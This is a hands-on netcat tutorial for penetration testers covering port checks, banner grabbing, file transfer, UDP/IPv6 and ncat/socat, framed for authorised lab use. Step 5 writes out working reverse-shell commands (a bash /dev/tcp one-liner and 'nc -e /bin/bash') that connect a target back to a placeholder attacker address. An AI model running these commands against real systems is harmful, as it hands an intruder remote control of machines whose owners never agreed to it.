## One tool, many jobs

Netcat (often `nc`, or `ncat`/`netcat` depending on the distro) opens a TCP or
UDP connection and pipes data through it. That simplicity is why it shows up
in every pentest: banner grabbing, port checks, file transfer, reverse shells.

This tutorial covers the flags and patterns you will actually use, and the
habits that keep you from accidentally attacking the wrong host.

## Learning objectives

- Identify open ports and grab service banners.
- Transfer files between two machines.
- Set up a listener and a reverse shell.
- Know when to use `ncat` or `socat` instead.

## Prerequisites

- `netcat` installed (`apt install netcat-openbsd` on Debian/Ubuntu, or
  `ncat` from nmap's suite).
- Two machines you control: your attack box and a lab target.
- Permission to connect to the target.

## Step 1 — Check if a port is open

The simplest use: connect to a port and see if it answers.

```bash
nc -vz target.local 80
```

Expected output:

```text
Connection to target.local 80 port [tcp/http] succeeded!
```

If the port is closed or filtered, you will see a timeout or
`Connection refused`. `-v` gives you the verbose output; `-z` means "scan
mode" (no data sent, just check).

## Step 2 — Grab a banner

Many services announce themselves on connect. Netcat lets you read it:

```bash
nc target.local 21
```

Expected output (FTP example):

```text
220 ProFTPD 1.3.5 Server (Debian) [::ffff:10.10.10.5]
```

The banner tells you the service and version, which is often enough to pick an
exploit. Press `Ctrl+C` to close.

## Step 3 — Send data and read the response

Netcat is a pipe. Anything you type goes to the remote service; anything the
service sends comes back.

```bash
nc target.local 25
```

Then type an SMTP command:

```text
EHLO test.local
```

The server responds with its capabilities. This is how you probe services that
have no dedicated client.

## Step 4 — Transfer a file

Netcat can move a file from one machine to another with no extra software.

On the receiver (the machine that will get the file):

```bash
nc -lvnp 4444 > received.txt
```

On the sender:

```bash
cat file.txt | nc target.local 4444
```

The receiver's `nc` writes whatever it receives to `received.txt`. When the
sender closes the connection, the receiver's `nc` exits.

Flags explained:

- `-l` listen mode.
- `-v` verbose.
- `-n` no DNS resolution (faster, avoids leaks).
- `-p 4444` port to listen on.

## Step 5 — Reverse shell (lab only)

A reverse shell makes the target connect back to you, which is useful when the
target cannot reach you directly but you can reach it.

On your attack box, start a listener:

```bash
nc -lvnp 4444
```

On the target, run (Linux example):

```bash
bash -i >& /dev/tcp/your-ip/4444 0>&1
```

Or with netcat if it is installed on the target:

```bash
nc your-ip 4444 -e /bin/bash
```

You will get a shell prompt on your listener. Type `id` to confirm.

> [!WARNING]
> Reverse shells are loud and often logged. Only use them on machines you are
> authorised to test, and prefer a staged payload or a framework handler when
> you need reliability.

## Step 6 — UDP and IPv6

Netcat handles UDP with `-u`:

```bash
nc -u target.local 53
```

For IPv6, add `-6`:

```bash
nc -6 target.local 80
```

## Step 7 — When to use ncat or socat

`ncat` (from nmap) adds SSL, proxies and better scripting. `socat` is more
powerful for bridging protocols. Examples:

```bash
ncat --ssl target.local 443
socat TCP-LISTEN:8080,fork TCP:target.local:80
```

Use plain `nc` for quick checks; reach for `ncat`/`socat` when you need
encryption or protocol translation.

## Common mistakes

- Forgetting `-l` on the listener, so it tries to connect instead of listen.
- Using `-p` on the client side when you should just give the port as an
  argument.
- Leaving a listener running after the test.
- Confusing `nc` variants: `netcat-openbsd` and `ncat` have different flags.
- Sending a reverse shell to a host you do not own.

## Practice lab

1. Use `nc -vz` to check five common ports on a lab host.
2. Grab the banner from FTP (21) and SSH (22).
3. Transfer a text file from your box to the target using netcat.
4. Set up a listener and a reverse shell on a lab machine; run `id` and `whoami`.
5. Repeat the file transfer over UDP and note the difference in behaviour.

## Further reading

- `man nc` and `man ncat` on your system.
- Nmap Netcat guide — https://nmap.org/ncat/
- GTFOBins — netcat entries for shell tricks.
